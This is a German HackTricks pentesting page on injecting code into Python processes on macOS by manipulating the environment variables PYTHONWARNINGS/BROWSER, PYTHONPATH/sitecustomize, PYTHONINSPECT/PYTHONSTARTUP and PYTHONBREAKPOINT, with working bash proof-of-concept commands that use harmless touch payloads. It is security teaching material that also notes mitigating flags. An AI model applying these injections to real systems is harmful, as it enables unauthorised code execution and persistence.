# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Injection in macOS-Python-Anwendungen

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Über die Umgebungsvariablen `PYTHONWARNINGS` und `BROWSER`

Wenn ein Angreifer die Umgebung eines Python-Prozesses kontrollieren kann, kann die Kombination aus `PYTHONWARNINGS` und `BROWSER` beim Import des Moduls `antigravity` durch Python die Ausführung von Befehlen auslösen, während eine manipulierte Warnungsoption verarbeitet wird. Die Technik nutzt, dass `antigravity` mit Pythons Modul `webbrowser` eine URL öffnet, wobei die Umgebungsvariable `BROWSER` berücksichtigt wird.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Über `PYTHONPATH` und `sitecustomize.py`

Beim normalen Start fügt Pythons Modul `site` systemspezifische Pfade hinzu und versucht anschließend, ein Modul namens `sitecustomize` zu importieren. Indem ein Angreifer-gelesenes Verzeichnis an den Anfang von `PYTHONPATH` gesetzt wird, kann ein Angreifer, der die Prozessumgebung kontrolliert, Python dazu bringen, vor dem Ziels script eine Payload zu importieren. Das Flag `-S` deaktiviert die automatische Initialisierung von `site`. Der isolierte Modus (`-I`) ignoriert `PYTHONPATH` und impliziert `-s` und `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Informationen zur Persistenz über eine beschreibbare Benutzer-Site anstelle eines geerbten `PYTHONPATH` finden Sie unter [Python-Startdateien `.pth`, `.start` und `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Über `PYTHONINSPECT` und `PYTHONSTARTUP` nach einem Skript

Ab CPython 3.13+ startet ein mit `PYTHONINSPECT=1` ausgeführtes Skript nach seinem Ende eine interaktive Sitzung. Wenn die Standardeingabe ein Terminal ist und PyREPL verfügbar ist, führt diese Sitzung die in `PYTHONSTARTUP` angegebene Datei **nach** dem Ziels script und vor der Eingabeaufforderung aus. Ein Angreifer, der sowohl die geerbten Variablen als auch eine lesbare Startdatei kontrolliert, kann daher Code im Zielprozess ausführen, ohne dessen Skript zu ändern. Dies ist ein Auslöser nach dem Skript, kein normaler Start-Hook.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Bei älteren CPython-Versionen, nicht-terminaler Standardeingabe oder wenn `PYTHON_BASIC_REPL` die einfache REPL erzwingt, führt diese Kette die Startdatei nicht aus. `-E` und `-I` ignorieren die Variablen `PYTHON*`. Prüfen Sie den tatsächlichen Interpreter und den Terminalkontext, bevor Sie sich auf diesen Weg verlassen.<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>Über `PYTHONBREAKPOINT`

Seit Python 3.7 (PEP 553) importiert und ruft die eingebaute Funktion `breakpoint()` auf, worauf auch immer `sys.breakpointhook` verweist. Dieses Ziel wird aus der Umgebungsvariable **`PYTHONBREAKPOINT`** (`package.module.callable`) übernommen. Sowohl der Import des angegebenen Moduls als auch der Aufruf der aufrufbaren Funktion erfolgen, bevor der Debugger normalerweise erscheint. Ein Angreifer, der die Umgebung eines Prozesses kontrolliert, der `breakpoint()` erreicht (häufig in Wartungs-/Debug-Skripten, und manchmal in Produktionspfaden verblieben), erhält dadurch die Möglichkeit, Code auszuführen.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

Anders als bei `PYTHONWARNINGS`/`PYTHONPATH` muss das Ziel hier tatsächlich einen Aufruf von `breakpoint()` erreichen. Es funktioniert aber auch allein über die **Import-Nebeneffekte** des angegebenen Moduls (verweisen Sie auf ein beliebiges importierbares Modul – zum Beispiel eines, das am Anfang von `PYTHONPATH` steht – und dessen oberste Ebene Code ausführt). Mit `PYTHONBREAKPOINT=0` wird der Hook vollständig deaktiviert.



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Hacking mit Umgebungsvariablen – elttam](https://www.elttam.com/blog/env/)
- [2] [site — Hook für standortspezifische Konfiguration](https://docs.python.org/3/library/site.html)
- [3] [Python-Befehlszeile und -Umgebung](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — Integriertes breakpoint() und PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [REPL-Dispatch des CPython-Interpreters (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Ausführung der Startdatei durch CPython PyREPL (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
